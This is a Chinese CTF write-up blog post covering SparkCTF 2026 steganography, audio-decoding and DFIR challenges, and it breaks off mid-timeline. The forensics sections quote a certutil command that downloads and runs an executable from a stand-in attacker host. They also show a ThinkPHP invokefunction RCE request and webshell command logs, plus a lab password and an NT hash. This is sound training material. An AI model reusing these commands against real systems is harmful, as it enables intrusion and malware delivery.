---
title: SparkCTF 2026
author: aristore
blog_name: Home | Aristore
blog_url: https://www.aristore.top/
source_url: https://www.aristore.top/posts/SparkCTF2026
published_at: '2026-12-29'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: Aristore 的个人博客，记录 CTF、渗透测试、数字取证、应急响应与独立开发中的学习、实践和思考。
license: 版权归原作者所有
content_hash: sha256:5c6a2fb77fbea931c76ad57fff294ba89504281daaa224fd96c24d3cd481a2a7
---

> **原文标题**：SparkCTF 2026
> **作者 / 博客**：aristore（[Home | Aristore](https://www.aristore.top/)）
> **原文链接**：<https://www.aristore.top/posts/SparkCTF2026>
> **发布日期**：2026-12-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

### 碎碎念

> 很荣幸受 `@willy周` 师傅邀请参与本次 SparkCTF 的出题，本次赛事我为 Misc 方向贡献了以 *SPY×FAMILY* 为主题的 8 道题（这篇博客仅包含这 8 题的题解）和 1 道压缩包 ~~套娃~~ 专项题（会在另一篇博客中单独放出），其中这 8 题涵盖了大部分常见的隐写类型和两道 DFIR 的入门题目，考虑到是给新生赛出题，大部分考点都是我认为比较经典 ~~老旧~~ 的，不过为了不让师傅们感到无趣，我参杂了少量冷门的考点，但愿这几题能让做过的师傅多少都有点收获吧 (￣∀￣)ゞ☆
>
> ![SparkCTF2026-1](./images/01.webp)

### MISSION 01 「为了世界和平，组建家庭吧」

#### Challenge

> 黄昏从 WISE 总部领到一张”模范家庭”参考照片，用于准备伊甸学园的面试材料。照片看上去平平无奇，但作为西国最强间谍，他注意到文件备注里写着一句话：**“真相藏在每个色彩最不起眼的角落里，四个维度缺一不可。”** 也许这张照片并不只是参考那么简单

#### Solution

**真相藏在每个色彩最不起眼的角落里** 意味着这是一道隐写题，注意到文件类型为 PNG 且本题出现在新生赛前期，不难猜到要考的是入门 Misc 必不可少的 LSB 隐写

> IMPORTANT
>
> LSB（最低有效位，即 **L**east **S**ignificant **B**it）指的是二进制数字中的最低位（第0位）。
>
> LSB 隐写是一种常见的信息隐藏技术，通过修改数字媒体（如图片、音频）的像素通道或采样值的最低有效位来嵌入秘密信息。因为最低位对数值影响最小，肉眼或人耳通常察觉不到明显变化。

我们通常会先使用 [zsteg](https://github.com/zed-0xff/zsteg) 快速地进行自动化分析，在 zsteg 无法直接给出结果的情况下还会进一步使用 StegSolve（该工具有许多修改版，此处不做推荐） 对图片进行更深入的分析

zsteg 能扫出 3 段 flag 碎片

![SparkCTF2026-2](./images/02.webp)

其中 **b1,g,lsb,xy** 用 zsteg 扫不出来（比赛时有不少缺这段的ꉂ(ˊᗜˋ)），用 StegSolve 分析

![SparkCTF2026-3](./images/03.webp)

注意到题目描述中强调了 **四个维度缺一不可**，目前在 RGB 三个位平面各找到了一块 flag 碎片，剩的那一块显然是在 Alpha 位平面上

但是这一层出题人没有采用前面的方式隐写，而是将 flag 碎片绘制在 0 位平面上，这也是 LSB 隐写的另一种经典考法

![SparkCTF2026-4](./images/04.webp)

按照 ARGB 的顺序拼接在一起即可得到最终的 flag

#### FLAG

flag

```
🚩flag{foRgeR_fAmily_PHOtO_hiDES_53cre7s_in_@l1_cOlOr_P1ANe5}
```

### MISSION 02 「被搅乱的入学证件照」

#### Challenge

> 伊甸学园要求提交证件照，但阿尼亚的照片在传真传输中被某种算法”搅乱”了，变成了一团像素漩涡。WISE 技术科回复说这**和一只著名的猫有关**。

#### Solution

题目附件能看出来是一张像素被打乱的图片，先对附件文件本身分析看是否能找到打乱的规律

![SparkCTF2026-5](./images/05.webp)

查看图片的 EXIF 信息时发现 User Comment 段写有内容 `猜你想要：(7_,7_,7_)`

> IMPORTANT
>
> EXIF（可交换图像文件格式，即 **Ex**changeable **I**mage **F**ile Format），用于将有用的元数据存储在数字图像文件中，包括拍摄时间和日期、所使用的相机和镜头，以及拍摄设置。
>
> 我们常用 [ExifTool](https://exiftool.org/) 来获取文件的元数据（包括图片的 EXIF 信息）。

至此这个文件本身挖掘不出别的新信息了，但是注意到题目描述强调了 **和一只著名的猫有关**，在搜索 `猫` `图片变换` `隐写` 相关描述后大概率能找到 **猫变换** 这个关键词

> IMPORTANT
>
> 猫变换（又称 **猫脸变换** / **Cat Map** / **Arnold Transform** / **Arnold’s cat map**）由数学家 Vladimir Igorevich Arnold 提出，是一种在数字图像处理中常用的**保面积可逆映射**。它最典型的应用是在图像加密和信息隐藏中作为**置乱**手段，通过改变像素的位置来打乱图像使图像变得杂乱无章，从而达到隐藏信息的目的。

由于网络上已有大量现成的脚本/工具了，此处不提供对应的解题脚本，但是毛遂自荐一下我自己的开源工具[arnold_decoder](https://github.com/aristorechina/arnold_decoder)（

猫变换需要提供两个参数（通常称为 a 和 b）以及变换次数，不难想到 User Comment 中给出的 `7_,7_,7_` 正是 参数 a、参数 b、变换次数 的范围，将其作为掩码进行爆破即可，共有 103 个候选结果

![SparkCTF2026-6](./images/06.webp)

#### FLAG

flag

```
🚩flag{Shuffle_The_Pixels_Enough_Times_And_The_Cat_Will_Come_Back}
```

### MISSION 03 「无线电社团的怪信号」

#### Challenge

> 阿尼亚误入了伊甸学园的无线电社团，正好录到一段奇怪的音频——听起来像老式调制解调器的尖叫声。社团学长说：**“这是冷战时期用来传图片的老技术。”** 阿尼亚心想：冷战？爸爸好像很熟悉这个词……

#### Solution

> TIP
>
> 本题为动态附件，flag 不唯一

注意到题目名称和题目描述中提到了**无线电**，不难想到本题考察的会是和无线电相关的内容

初听附件音频，能明显听出音频分成 3 个截然不同的部分，且这三部分的特征都十分明显

第一段音频的前几秒能听出来十分明显的 SSTV 的固定的标准特征（校准头）

> IMPORTANT
>
> SSTV（慢扫描电视，即 **S**low-**S**can **T**ele**v**ision）是一种主要用于业余无线电领域的静态图像传输方法，允许爱好者通过无线电波发送和接收黑白或彩色的图片，核心是将图像信息“翻译”成音频信号进行传输。
>
> 这类音频的最前面约 3 秒能听出明显特征，常用工具有 RX-SSTV、QSSTV、Robot36 等。

本题用的模式是 Robot 36

![SparkCTF2026-7](./images/07.webp)

得到第一个碎片 `flag{inside_t#e_club_anYa_hE@rd_s$+v_on_+He_radio_`

第二段音频能明显听出音频有长有短，显然是摩斯电码

> IMPORTANT
>
> Morse Code（又称 **摩斯电码** / **摩尔斯电码** / **摩斯密码** / **莫尔斯电码**）是一种通过 **点（短信号，持续1个时间单位）**和**划（长信号，持续3个时间单位）** 的不同组合来表示字母、数字和标点符号的编码系统，字符之间用3个时间单位的间隔分隔，单词之间用7个时间单位的间隔分隔。

![SparkCTF2026-8](./images/08.webp)

得到第二个碎片（根据 SSTV 解出的图片给出的要求，此处使用下划线取代空格，字母全小写）`morse_from_a_telegraph`

第三段音频能听出来是电话的按键音

> IMPORTANT
>
> DTMF（双音多频信号，即 **D**ual-**T**one **M**ulti-**F**requency）是一种用于电话拨号和人机交互的信号编码标准。每个按键由**两个不同频率的正弦波叠加**表示：一个取自低频组，一个取自高频组，共 8 个频率构成 4×4 矩阵，16 个组合对应 16 个按键（0–9、*、#、A–D）。简单来说就是电话按键拨号时发出的那种“嘀——”声背后的技术标准。
>
> 前面这么说可能比较抽象，这里举一个例子：*名侦探柯南：战栗的乐谱(2008)* 中有一个使用电话的按键音拨号的[名场面](https://www.bilibili.com/bangumi/play/ep325900/?share_source=copy_web&t=4246)
>
> ![SparkCTF2026-9](./images/09.webp)

![SparkCTF2026-10](./images/10.webp)

此处解出的是 `95#97#110#100#95#100#116#77#102#95#111#110#95#97#45#107#101#121#80#97#100#125`，很明显是用 `#` 分隔的 ASCII 码（十进制），用 [Find / Replace, From Decimal - CyberChef](https://gchq.github.io/CyberChef/#recipe=Find_/_Replace(%7B'option':'Regex','string':'%23'%7D,'%20',true,false,true,false)From_Decimal('Space',false)&input=OTUjOTcjMTEwIzEwMCM5NSMxMDAjMTE2Izc3IzEwMiM5NSMxMTEjMTEwIzk1Izk3IzQ1IzEwNyMxMDEjMTIxIzgwIzk3IzEwMCMxMjU) 解即可

得到第三个碎片 `_and_dtMf_on_a-keyPad}`

拼起来得到最终 flag 为 `flag{inside_t#e_club_anYa_hE@rd_s$+v_on_+He_radio_morse_from_a_telegraph_and_dtMf_on_a-keyPad}`

#### FLAG

flag

```
🚩flag{inside_the_club_anya_heard_sstv_on_the_radio_morse_from_a_telegraph_and_dtmf_on_a_keypad}
```

### MISSION 04 「贝姬的闺蜜密信」

#### Challenge

> 贝姬偷偷塞来一张纸条，上面是一段 Base64 编码。阿尼亚读心后发现贝姬心里在念叨：**“有些秘密藏在肉眼看不见的缝隙里，有些秘密藏在等号 ’=’ 的尾巴尖上。”** 阿尼亚歪了歪头：等号的尾巴？

#### Solution

> TIP
>
> 本题为动态附件，flag 不唯一

这里放其中一个附件的内容：

text

```
16IKp5pu444GN44Gu5LiK44GnIH==
26LiK44KL44K3​​​​​​​​​‍‍‍​​​​44Or44​​​​​​​​​‍‍​​​​‍Ko44OD44OIIA==
35pys6Z+z44Gv6IO444Od44OD44Kx44Gr5LuV6Iie44Gj44Gm44GK44GT44GGIG==
455aO44KJ44Gq6​​​​​​​​​‍‍‍​​‍​Laz6Z+zIB==
544Oq44K644Og​​​​​​​​​‍‍‍​‍​​44KS5bSp44GV44KM44KL44KI44GG44GqIH==
644Gd44KT44Gq44OO44Kk44K644KC5b+D5Zyw6Imv44GEIC==
744OJ44K/44OQ​​​​​​​​​​‍‍​​​‍​​​​​​​​​​‍‍‍​‍​44K/44Gq5pel44CF4​​​​​​​​​‍‍​​‍‍​4KSIH==
844OB44Kw44OP44Kw4​​​​​​​​​‍‍​‍‍​​4G​​​​​​​​​‍‍​​​​‍q5q2p5bmF44Gn5q2p44GE44Gm44GE44G​​​​​​​​​‍‍​​‍‍‍PIE==
957mL44GE44Gg5omL44G​​​​​​​​​‍‍‍‍​‍‍u5bmz44GrID==
1056K644GL44Gr5oSf44GY44KL5rip44KC44​​​​​​​​​‍​‍​‍‍‍KKIC==
116Kqw44KC44GM552A6aO+44​​​​​​​​​‍‍​​​​‍KK6LiK44KL44Ki44Kv44K/44O8I​​​​​​​​​‍‍​‍​‍‍D==
1244Gd44KM44Gn44KC5L2V5Yem44GL​​​​​​​​​‍‍‍​‍​‍IK==
135ZCb44Go5YO​​​​​​​​​‍​‍​‍‍‍V44Gu5Lya6Kmx44Gu6Z​​​​​​​​​‍‍​​​​‍qZ6ZaTIG==
146KaL44GI6Zqg4​​​​​​​​​‍​​‍​‍‍4KM44GX44Gm44GE44KLIB==
155oOz44GE44Gv5oqV44​​​​​​​​​‍‍‍​‍​‍GS5ZCI44GG44G744Gp44GrIG==
165a​​​​​​​​​‍​‍‍‍‍‍6J5aC144GZ44KL5L​​​​​​​​​‍‍‍‍​​‍iN5oCd6K2wIO==
1744GE44Gk44GL57WC44KP44K​​​​​​​​​‍‍​‍‍‍‍L44GT44KT44Gq5pel44CF44Gg44GR44GpIG==
185LuK44Gv44G+44GgIE==
1944GT44Gu​​​​​​​​​‍‍‍​‍​‍44OP44OB44O​​​​​​​​​‍​‍‍‍‍‍j44Oh44O​​​​​​​​​‍‍​‍​‍‍B44Oj44GnIF==
205q2q44Gq5YOV44KJ44GuIP==
215p​​​​​​​​​‍‍​‍‍‍​iO5pel44KS6aGY44Gj44Gm44GE44KLIG==
226Z​​​​​​​​​‍‍​‍‍‍‍m944GM6JC944Gh44KL6aCDIC==
2344G844KE44GR44KL44K344Or44K​​​​​​​​​‍‍‍​‍‍‍o44OD44OIID==​​​​​​​​​‍​‍‍‍‍‍
245Y​​​​​​​​​​‍‍​​‍​il44Gu6aGU44KS57qP44Gj44Gm5aSc44KS6a​​​​​​​​​‍‍​​‍​‍eG44GR44KLIG==
255a6M55Kn44Gr44G/44Gb44GfID==
265LiN5Y+v6IO944Gv44G+44K​​​​​​​​​‍‍‍​​‍​L44Gn44Gq44GE44KI44GG44GqIE==
2744Gd44KT44Gq55CG5oOz44KS6L+94​​​​​​​​​​‍‍​​​​4GE44​​​​​​​​​‍​‍‍‍‍‍GL44GR4​​​​​​​​​‍‍‍​‍‍‍4GmIF==
284​​​​​​​​​‍‍​‍​​‍4Kv44K/44Kv44​​​​​​​​​‍‍​​‍​​K/44Gr55ay4​​​​​​​​​​‍‍​‍‍‍4KM44GmIP==
2944​​​​​​​​​‍‍​‍​​​OH44Kz44Oc44Kz44Gr5pOm44KK5rib44KL5b+D44KSIH==
3057mL44G​​​​​​​​​‍​‍‍‍‍‍O5q2i44KB44KL5YWJ44GvIA==
315L2V5pmC44GL44Gu5YOV44Go44Gu57SE5p​​​​​​​​​‍‍​​​‍‍2fIG​​​​​​​​​‍‍​‍​​​==
326KaL5LiK44GS44G​​​​​​​​​‍‍​​​​‍f56m644KS5rqA44Gf44GZ44K544OG44OpIB==
3344Gd44Gu5LiA44Gk5LiA44Gk44GMIG==
346YGV44GG6KiY5oa2IOaK​​​​​​​​​‍‍‍​​‍​seOBiOOBpua1ruOBi+OB​​​​​​​​​‍‍​​​​‍tk==
355a2k54us44Gq556s44GNIE==
366IO444Gr56eY44​​​​​​​​​‍​​​​‍‍KB44Gf5ZCb44Gu5b+D44Gu5YaFIE==
376Kqt44G/6Kej44GR4​​​​​​​​​‍‍‍​‍​​4Gf44Gu44Gq44KJIG==
3844Gq44KT44Gm5oKp44KA5pel44KC44GC44KL44GR44KM44GpIJ=​​​​​​​​​‍‍​​‍​‍=
3944​​​​​​​​​‍‍‍​​‍​GZ44KM6YGV44GE44Gq44GM44​​​​​​​​​‍​‍‍‍‍‍KJIG==
405LiN5o+D44GE44Gq5b+D44Gn44KC5ZCR44GN5ZCI44Gj44Gm44GE​​​​​​​​​‍​‍​​‍‍44Gf44GE44KT44GgIO==
416KaL44GI44Gq44GE44KC44Gu44Gr5oSb44Gv5r2c44KT44Gn44GE44KLID==
426Kqw44KC​​​​​​​​​‍‍‍​‍​​44GMIJ==
436Kqw44Gr4​​​​​​​​​‍‍​​‍​‍4KC6KaL44G​​​​​​​​​‍‍​​‍‍‍b4​​​​​​​​​‍‍​​​​‍4Gq44GEIF==
446aGU44KS6​​​​​​​​​‍​​‍‍‍​Zqg4​​​​​​​​​‍‍​‍‍‍‍4G​​​​​​​​​‍‍​​‍‍‍X44Gm44KLIP==
4544Gd44KM44Gv5aSn5L​​​​​​​​​‍‍‍​​‍​qL44Gq5Lq644KS5oOz44GGIH==
465YSq44GX44GV44Gu6Ki8I​​​​​​​​​‍‍​​​​‍D==
476Kq​​​​​​​​​‍‍‍​​​​w44KC44GM552A6aO+44KK6LiK44KL44Ki44Kv44K/44O​​​​​​​​​​‍​​​‍‍8IH==
4844Gd44KM44Gn44KC5YOV44KJIE​​​​​​​​​‍‍‍‍​​‍==
495omL44​​​​​​​​​‍​‍‍‍‍‍Go5omL44KS57mL44GO5LuK5pel44KC5o+P44GPIG==
5044G+44Gg6KaL44Gs44K544OI44O844Oq44O8IF==
515o+644KL44GM44Gq44GE5oOz44GE44Gv44GE44Gk44GX44GLIG==
5244K344OK44Oq44Kq44KS6LaK44GI44KLIH==
5344GE44Gk44GL57WC44KP44KL44GT44KT44Gq5pel44CF44Gg44GL44KJIG==
545LuK44Gv44Gf44GgIP==
5544GT44Gu44OP44OB44Oj44Oh44OB44Oj44GnIH==
565q2q44Gq5LiW55WM44KSIN==
576I+v6bqX44Gr6Iie44GE6LiK44KLIA==
```

其实在一些文本编辑器中能看出来存在零宽字符隐写（比如 Typora 的代码块就能看出来）

![SparkCTF2026-11](./images/11.webp)

统计发现使用的是 `U+200B` 和 `U+200D` 这两种零宽字符

![SparkCTF2026-12](./images/12.webp)

在搜索引擎中以 **零宽字符隐写** 为关键词检索即可发现大量在线提取工具，勾选对应零宽字符即可解出 flag 的前半部分 `flag{WakuWaKu_you_know_2er0_wid7h_charaCter_StegaNograp#y_`

flag 的后半部分显然就在这段可见文本中

按理来说应该不难看出每一行都是 Base64，但是逐行解码后你只能得到日文歌词（题外话ヽ(o´∀`)ﾉ♪♬ 这里放的是 幾田りら 的 *Actor*）

但是如果出题人只是想给出歌词的话为啥不给整段的 Base64 而是分成逐行给出呢？那当然是因为这里存在隐写啦(◍´꒳`◍)

> IMPORTANT
>
> 让我们先回顾一下 Base64 编码是如何实现的。
>
> 1. 字符表与 6 bit 分组
>
> Base64 使用 64 个可见字符：
>
> 每个字符对应一个 6 bit 值（索引 ）。编码时把输入字节流每 **3 字节（24 bit）** 切成 **4 个 6 bit 组**，逐组查表：
>
> 字节字节字节
>
> 例：
>
> 2. 长度不是 3 的倍数：补位与 `=`
>
> 当输入长度  时，末尾不足 3 字节，需要补 0 凑成完整的 6 bit 组，再用 `=` 占位。
>
> **情况 A：剩 1 字节（ bit）**
>
> 输出 2 个字符 + `==`。 的低 **4 bit 是补的 0**。
>
> **情况 B：剩 2 字节（ bit）**
>
> 输出 3 个字符 + `=`。 的低 **2 bit 是补的 0**。
>
> 概括一下：
>
> | 输入长度 | 输出形态 | 补位比特数 | 位置 |
> | --- | --- | --- | --- |
> |  | `XXXX` |  | — |
> |  | `XX==` |  | 第 2 字符低 4 位 |
> |  | `XXX=` |  | 第 3 字符低 2 位 |
>
> 3. 解码时补位被丢弃
>
> 解码器逆运算：把 4 个 6 bit 拼成 24 bit，再按 `=` 的个数截断有效字节数：
>
> 只取前
>
> 末尾的 `0000`（补位）**不参与结果**，也就是说**补位比特的取值，不影响解码输出**。

> IMPORTANT
>
> 至此想必大家都能猜出此处隐写的原理了，既然补位在”编码→解码”往返中会被丢弃，那么**它们可以被任意改写而不改变解码结果**。
>
> 1. 可隐写容量
>
> 对一条 Base64 字符串，若它以 `==` 结尾，可藏  bit；以 `=` 结尾，可藏  bit；无 `=`，可藏  bit。
>
> 记第  个字符的 6 bit 值为 ，则：
>
> 原始数据可替换原始数据可替换
>
> 高  位（或高  位）属于原始数据，必须保留；低  位（或低  位）是补的 0，可替换为秘密比特。
>
> 2. 写入
>
> 以 `XX==` 为例，要把 4 bit 秘密  写进第 2 个字符：
>
> 即**保留高 2 位、替换低 4 位**，再查表得到新字符。解码时低 4 位仍被丢弃，输出不变。
>
> 正常解码：仍得原字节隐写读取：取低位得
>
> 3. 读取
>
> 对每条以 `==` 结尾的 Base64 串，取倒数第 3 个字符（最后一个有效字符）的索引低 4 位；以 `=` 结尾取倒数第 2 个字符的低 2 位。把各条取出的比特按顺序拼接，每 8 bit 还原一个字节：

改写补位后的串仍是合法 Base64（补位本就”应该”是 0，改它不违反任何规范），任何标准解码器都能解出原内容，因此它可以用于隐藏信息

不过这种隐写方式的缺点也很明显，每条串容量固定且很小（`==` 给 4 bit，`=` 给 2 bit，要藏较多数据的话就需要**大量**以 `=`/`==` 结尾的 Base64 串），而且只能改补位还依赖输入长度 （若原始数据长度恰为 3 的倍数就没有补位，容量为 0），因此遇到很多行 Base64 串就能考虑是不是 Base64 补位隐写了( ¬‿¬)✧

这里放一个提取脚本：

python

```python
1import re
2
3B64CHAR = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/'
4
5def extract(path):
6    bits = []
7    for line in open(path, encoding='utf-8'):
8        for seg in re.findall(r'[A-Za-z0-9+/=]+', line):
9            if seg.endswith('=='):
10                bits.append(format(B64CHAR.index(seg[-3]) & 0b1111, '04b'))
11            elif seg.endswith('='):
12                bits.append(format(B64CHAR.index(seg[-2]) & 0b11, '02b'))
13    bitstr = ''.join(bits)
14    return bytes(int(bitstr[i:i+8], 2) for i in range(0, len(bitstr)-7, 8))
15
16data = extract('attachment.txt')
17print(data.decode())
```

解出 flag 的后半部分 `and_b64_padDin9_stego}`

#### FLAG

flag

```
🚩flag{wakuwaku_you_know_zero_width_character_steganography_and_b64_padding_stego}
```

### MISSION 05 & 06 「追踪“黄昏”的数字足迹」

#### Challenge

> 东国柏林特市政厅总务处后勤科初级采购员弗里茨·瓦格纳的工作机遭遇精准钓鱼攻击。西国特工“黄昏”伪装成税务局稽查科，以“发票违规整改”为由诱导其执行恶意宏，窃取了包含国家统一党内部会议物资清单的敏感文件。你作为东国国家保安局（SSS）反间谍科新晋调查员需要审查该工作机，还原攻击链路，评估泄密损失，并溯源“黄昏”的 C2 节点。

#### Solution

这是出题人第一次出磁盘/内存取证题，可能出得不太好，还请师傅们见谅(๑•́ ₃ •̀๑)

> IMPORTANT
>
> 这两题的 WriteUp 不会涉及原理的讲解，请读到这里的师傅们自行寻找取证工具并学习相关的取证知识，下面列举一些电子取证相关的学习网站：
>
> - [Forensics-Wiki](https://www.forensics-wiki.com/)
> - [DigiForensics](https://www.digiforensics.cn/wiki)
> - [西电电子数据取证 Wiki](https://forensics.xidian.edu.cn/)

##### 磁盘取证部分

![SparkCTF2026-13](./images/13.webp)

1. 计算机的操作系统 Build 版本号是？

text

```
122631
```

2. 计算机的主机名是？

text

```
1BERLINT-PC01
```

![SparkCTF2026-14](./images/14.webp)

3. 弗里茨账户的 SID 后四位是？（格式：4 位数字）

text

```
11001
```

![SparkCTF2026-15](./images/15.webp)

4. IMAP 服务器 IP 是？（格式：IPv4 地址）

> 可以在 `\Users\fritz.wagner\AppData\Roaming\Thunderbird\Profiles\5nu239z8.default-release\logins.json` 找到

text

```
110.10.10.3
```

5. 钓鱼邮件的发件人邮箱地址是？（格式：邮箱地址；示例：[username@example.com](mailto:username@example.com)）

text

```
1audit@tax-audit.lvh.me
```

6. 钓鱼邮件的主题是？

text

```
1***UNCHECKED*** 【重要】发票违规整改通知（编号：BG-2026-1001）
```

![SparkCTF2026-16](./images/16.webp)

7. 钓鱼邮件附件文件的 MD5 哈希值是？（格式：32 位十六进制字符串，字母全小写）

text

```
12643133baba721f295ad4d4ae5da8579
```

8. 下载的恶意载荷的完整 URL 是？（格式：完整 URL；示例：[https://www.example.com/payload.bin）](https://www.example.com/payload.bin%EF%BC%89)

右键查看属性就能看到这个快捷方式的目标是 `C:\Windows\System32\cmd.exe /c certutil -urlcache -split -f http://tax-audit.lvh.me/sys_check.exe %TEMP%\svchost_update.exe && start /b %TEMP%\svchost_update.exe`

text

```
1http://tax-audit.lvh.me/sys_check.exe
```

![SparkCTF2026-17](./images/17.webp)

9. 恶意载荷的 SHA-1 哈希值是？（格式：40 位十六进制字符串，字母全小写）

text

```
15fc8e78ea2fa7d7306f42975462c54554cac081c
```

![SparkCTF2026-18](./images/18.webp)

10. 攻击者植入的计划任务名称是？

text

```
1TaxSync
```

![SparkCTF2026-19](./images/19.webp)

11. 被窃取的敏感清单文件的 MD5 值是？（格式：32 位十六进制字符串，字母全小写）

text

```
1439c420115f88036b148f75f661b990e
```

![SparkCTF2026-20](./images/20.webp)

12. 弗里茨首次访问 *.lvh.me 域名的具体时间（UTC+0）是？（格式：YYYY-MM-DD HH:MM:SS；示例：2000-01-01 12:34:56）

text

```
12026-10-13 16:01:05
```

13. 弗里茨在市政厅 OA 的登录密码是？

text

```
1BerlintOA2024!
```

##### 内存取证部分

1. 系统启动时间（UTC+0）是？（格式：YYYY-MM-DD HH:MM:SS；示例：2000-01-01 12:34:56）

![SparkCTF2026-21](./images/21.webp)

text

```
12026-10-13 15:52:13
```

2. explorer.exe 的 PID 是？

![SparkCTF2026-22](./images/22.webp)

> `pslist` 报告，进程名 `explorer.exe`，`image_path = C:\Windows\Explorer.EXE`，创建时间 `2026-10-13T15:52:56.659Z`，父进程 PID 1000

text

```
11564
```

3. thunderbird.exe 的 PID 是？

![SparkCTF2026-23](./images/23.webp)

> `pslist` 报告，进程名 `thunderbird.exe`，创建时间 `2026-10-13T15:56:49.923Z`，退出时间 `2026-10-13T15:59:08.586Z`，父进程 PID 1564（explorer.exe）。

text

```
13784
```

4. 恶意进程的完整可执行文件路径是？（格式：Windows 完整路径；示例：C:\Windows\System32\notepad.exe）

![SparkCTF2026-24](./images/24.webp)

> `pslist`/`cmdline` 报告中 `image_path` 与 `command_line` 均记录为 `C:\Users\FRITZ~1.WAG\AppData\Local\Temp\svchost_update.exe`（8.3 短路径格式）。该进程伪装为系统服务名 `svchost_update`，实际位于用户 Temp 目录。

text

```
1C:\Users\fritz.wagner\AppData\Local\Temp\svchost_update.exe
```

![SparkCTF2026-25](./images/25.webp)

5. 连接到外部 C2 的本地进程 PID 是？

> `netstat` 报告，PID 508（`svchost_update`）存在 ESTABLISHED 连接：`10.10.10.20:51299 → 10.10.20.10:443`。

text

```
1508
```

6. 上述连接使用的远端端口号是？

> 同上 netstat 记录，`remote_address = 10.10.20.10`，`remote_port = 443`。

text

```
1443
```

7. 恶意进程的内存页的起始虚拟地址是？

![SparkCTF2026-26](./images/26.webp)

> `malfind` 报告，PID 508（`svchost_update`）存在私有可执行 VAD：`start = 4456448`，`end = 4661247`。

text

```
14456448
```

8. 攻击者在系统中添加的环境变量的值是？

![SparkCTF2026-27](./images/27.webp)

> 注册表 `HKCU\Environment`（fritz.wagner 的 NTUSER.DAT，`\REGISTRY\USER\S-1-5-21-4150290382-2384939697-4131604842-1001`）中存在非标准变量 `WISE_TARGET = Desmond`（REG_SZ 类型），与标准变量 Path、TEMP、TMP 并列。该变量同时出现在 explorer.exe（PID 1564）、cmd.exe（PID 2572）、conhost.exe（PID 3516）、DumpIt.exe（PID 6104）的进程环境变量中。

text

```
1Desmond
```

9. 弗里茨账户的 NT 哈希值是？（格式：32 位十六进制字符串，字母全小写）

![SparkCTF2026-28](./images/28.webp)

> `hashdump` 报告，用户名 `fritz.wagner`，RID 1001，`nt_hash = 8ab5a6ea9bd8cdd110fe9af74d944620`，`lm_hash = aad3b435b51404eeaad3b435b51404ee`（空 LM 哈希）。

text

```
18ab5a6ea9bd8cdd110fe9af74d944620
```

### MISSION 07 「枭行动·代号 STRIX」

#### Challenge

> 2026 年 10 月 18 日凌晨，伊甸学园家长报名门户遭入侵，一批家长报名数据被窃走。10 月 21 日 09:12，总部对服务器执行断网封存。
>
> 但封存不等于干净——这台机器交到你手上时，里面还是案发时的原样。
>
> 你将以普通用户 `franky` 登录封存现场，总部已把应急响应工单发到你的终端。按工单完成取证与处置，全程由总部远程核验；全部完成后，flag 将在工单末尾解锁。
>
> **连接方式**（实例开通后）：
>
> bash
>
> ```bash
> 1ssh -p <实例端口> franky@<实例地址>
> 2密码：franky2026
> ```

#### Solution

text

```
1      ,_,
2     (o,o)
3     {`"'}
4     -"-"-
5     WISE 情报部 · 应急响应工单
6     MISSION-07 「枭行动 · 代号 STRIX」
7     目标主机: strix-safehouse(伊甸学园家长报名门户)
8
9 2026-10-18 02:41 前后该门户遭入侵,家长报名数据被窃。
10 10-21 09:12 总部执行断网封存——但植入物在机器上仍然活着。
11 你持有普通权限账户 franky。查明它、清除它、修复它。
12
13 任务进度 [0/10] ░░░░░░░░░░░░░░░░░░░░
14 ...
15 Flag: flag{████████-████-████-████-████████████}
```

0. 登录与权限确认

shell

```shell
1franky@ret2shell-145-11-1792995112:~$ id
2uid=2100(franky) gid=2100(franky) groups=2100(franky),4(adm)
3franky@ret2shell-145-11-1792995112:~$ sudo -l
4User franky may run the following commands on ret2shell-145-11-1792995112:
5    (root) NOPASSWD: /usr/local/bin/strix
```

sudo 只有 `strix` 免密，其它命令提不了权。好在 franky 在 `adm` 组里，`/var/log` 下的日志直接可读，取证不受影响。

先看下主机上跑了什么：

shell

```shell
1franky@ret2shell-145-11-1792995112:~$ ss -tlnp
2tcp   0.0.0.0:22   LISTEN
3tcp6  :::80        LISTEN
4franky@ret2shell-145-11-1792995112:~$ ls /var/www/html
5application  public  runtime  storage  thinkphp
6franky@ret2shell-145-11-1792995112:~$ grep THINK_VERSION /var/www/html/thinkphp/base.php
7define('THINK_VERSION', '5.0.22');
```

ThinkPHP **5.0.22**——这个版本自带著名的 `invokefunction` RCE，基本可以预判入侵手法了。

1. 翻 Web 日志：找到入口

shell

```shell
1franky@ret2shell-145-11-1792995112:~$ cat /var/log/apache2/access.log
```

前 24 行是 `203.0.113.77` 的 dirsearch 目录爆破（robots.txt、admin、phpinfo、backup.zip……），全部 404，第 25 行画风一变：

text

```
1203.0.113.66 - - [18/Oct/2026:02:41:07 +0000] "GET /index.php?s=%2Findex%2F%5Cthink%5Capp%2Finvokefunction&function=c...
2203.0.113.66 - - [18/Oct/2026:02:43:11 +0000] "GET /static/autoplay_a7f3.php?cmd=echo%20%27PWNED_STEP1%27%3B ...
3203.0.113.66 - - [18/Oct/2026:02:43:58 +0000] "GET /static/autoplay_a7f3.php?cmd=system%28base64_decode%28%27aWQ%3D%27%29%29 ...
```

T2、T3、T4 一次拿齐：

- **攻击源 IP = `203.0.113.66`**（.77 是扫描噪音）
- **首次攻陷时间** = 02:41:07 那发 ThinkPHP RCE，即 `2026-10-18T02:41:07`
- **首个 webshell** = `autoplay_a7f3.php`（02:43:11 首次出现访问）

T1 的路由参数把 URL 解码即可：`%2F`→`/`，`%5C`→`\`，得 `/index/\think\app/invokefunction`——正是 TP5 经典的 `s=/index/\think\app/invokefunction&function=call_user_func_array` 打法，与版本 5.0.22 吻合。

两个疑点：

1. 每行结尾的 `...` 是文件里真实存在的字符，**日志被人为截断**；
2. 顺手去看 ThinkPHP 自己的日志，想找完整请求：

shell

```shell
1franky@ret2shell-145-11-1792995112:~$ ls -la /var/www/html/runtime
2# 空目录
```

runtime 也被清了。不过没关系——webshell 的每条命令都是 `base64_decode('...')` 形式，把日志里的 base64 逐段解开，攻击者干过什么就全出来了。

2. 解码 base64，还原完整攻击链

日志里 22 处 `cmd=system%28base64_decode%28%27...%27%29%29`，解码后按时间排开就是完整攻击时间线：

| UTC 时间 | 解码后的命令 | 目的 |
| --- | --- | --- |
| 02:43:58 | `id` | 确认权限（www-data） |
| 02:44:45 | `uname -a` | 系统信息 |
